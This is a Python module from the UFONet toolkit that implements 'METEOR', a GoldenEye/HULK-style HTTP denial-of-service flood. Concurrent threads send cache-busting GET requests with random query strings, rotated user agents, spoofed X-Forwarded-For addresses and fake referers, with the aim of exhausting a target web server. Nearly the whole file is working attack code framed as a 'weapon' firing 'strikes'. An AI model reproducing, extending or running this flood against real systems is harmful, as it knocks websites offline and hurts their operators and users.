#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._http_attack import (
    AttackError,
    MAX_CONCURRENCY,
    AttackStats,
    SocketRegistry,
    bounded_float,
    bounded_int,
    effective_concurrency,
    load_user_agents,
    make_http_connection,
    make_tls_context,
    parse_target,
    resolve_target,
)
import random, string, threading, time

# UFONet GoldenEye / HULK style (METEOR) - HTTP flood with cache-busting unique URIs
#
# This is the historical count-based weapon.  It keeps its original
# "rounds = number of requests" semantics, but the transport was rewritten:
# it now uses the native HTTP stack (connection reuse, explicit timeouts,
# TLS verification on by default) instead of an un-timed 'requests' call
# with verify=False that could hang forever on a stalled peer.

def _rand(n):
    return ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(n))

def meteorize(self, target, rounds, proxy=None):
    """Fire `rounds` cache-busting GET requests and report the outcome."""
    n = 0
    total = max(1, int(rounds))
    try:
        parsed = parse_target(target)
        resolved = resolve_target(
            parsed,
            allow_private=getattr(self, 'allow_private', False),
        )
        timeout = bounded_float(
            getattr(self, 'timeout', 8.0), 'timeout', 0.1, 60.0)
        strict_tls = bool(getattr(self, 'strict_tls', True))
        agents = getattr(self, 'agents', None) or load_user_agents()
        concurrency = effective_concurrency(
            bounded_int(
                getattr(self, 'concurrency', 8), 'concurrency', 1, MAX_CONCURRENCY))
        stats = AttackStats()
        socket_registry = SocketRegistry()
        stop_event = threading.Event()

        def worker(worker_id):
            connection = None
            tls_context = (
                make_tls_context(strict_tls, alpn_protocols=('http/1.1',))
                if resolved.target.use_ssl else None)
            while not stop_event.is_set():
                # Reserve a slot before sending so the weapon never fires more
                # requests than the operator asked for.
                if not stats.reserve('sent', total):
                    break
                try:
                    if connection is None:
                        connection = make_http_connection(
                            resolved, timeout, tls_context)
                        connection.connect()
                        if connection.sock is not None:
                            socket_registry.register(connection.sock)
                    params = {
                        _rand(6): _rand(8),
                        _rand(6): _rand(8),
                        '_': str(random.randint(1, 10**12)),
                        'rnd': _rand(12),
                    }
                    query = '&'.join('%s=%s' % (k, v) for k, v in params.items())
                    path = resolved.target.path
                    path += ('&' if '?' in path else '?') + query
                    headers = {
                        'User-Agent': str(agents[worker_id % len(agents)]).strip(),
                        'Accept': '*/*',
                        'Cache-Control': 'no-cache, max-age=0',
                        'Pragma': 'no-cache',
                        'X-Forwarded-For': '.'.join(
                            str(random.randint(1, 254)) for _ in range(4)),
                        'Referer': 'https://www.google.com/?q=' + _rand(8),
                    }
                    connection.request('GET', path, headers=headers)
                    response = connection.getresponse()
                    response.read(65536)
                    stats.increment('responses')
                    if not response.isclosed():
                        live = connection.sock
                        connection.close()
                        socket_registry.unregister(live)
                        connection = None
                except Exception:
                    stats.increment('errors')
                    if connection is not None:
                        live = connection.sock
                        try:
                            connection.close()
                        except Exception:
                            pass
                        socket_registry.unregister(live)
                        connection = None
                    stop_event.wait(0.05)
            if connection is not None:
                live = connection.sock
                try:
                    connection.close()
                except Exception:
                    pass
                socket_registry.unregister(live)

        threads = []
        for worker_id in range(concurrency):
            thread = threading.Thread(
                target=worker, args=(worker_id,), daemon=True)
            thread.start()
            threads.append(thread)

        # Wait until the requested number of requests has been sent (or the
        # workers have exhausted the target and are retrying).
        deadline = time.time() + max(10.0, total * 2.0)
        while time.time() < deadline and stats.get('sent') < total:
            if not any(t.is_alive() for t in threads):
                break
            time.sleep(0.05)
        stop_event.set()
        socket_registry.close_all()
        for thread in threads:
            thread.join(timeout=2)

        n = stats.get('sent')
        print("[Info] [AI] [METEOR] Strikes fired [" + str(n) + "/" + str(total) +
              "] -> [HIT!] responses=" + str(stats.get('responses')) +
              " errors=" + str(stats.get('errors')))
    except AttackError as exc:
        print("[Error] [AI] [METEOR] Invalid target or configuration -> [" +
              str(exc) + "]")
    except Exception:
        print("[Error] [AI] [METEOR] Failing to engage... -> Is still target online? -> [Checking!]")

class GOLDENEYE(object):
    def __init__(self, strict_tls=True, allow_private=False, timeout=8.0, concurrency=8):
        self.agents = load_user_agents()
        self.user_agent = self.agents[0]
        self.strict_tls = bool(strict_tls)
        self.allow_private = bool(allow_private)
        self.timeout = timeout
        self.concurrency = concurrency

    def attacking(self, target, rounds, proxy=None):
        print("[Info] [AI] HTTP cache-bust flood (METEOR) is ready to fire: [", rounds, "strikes ]")
        meteorize(self, target, rounds, proxy)
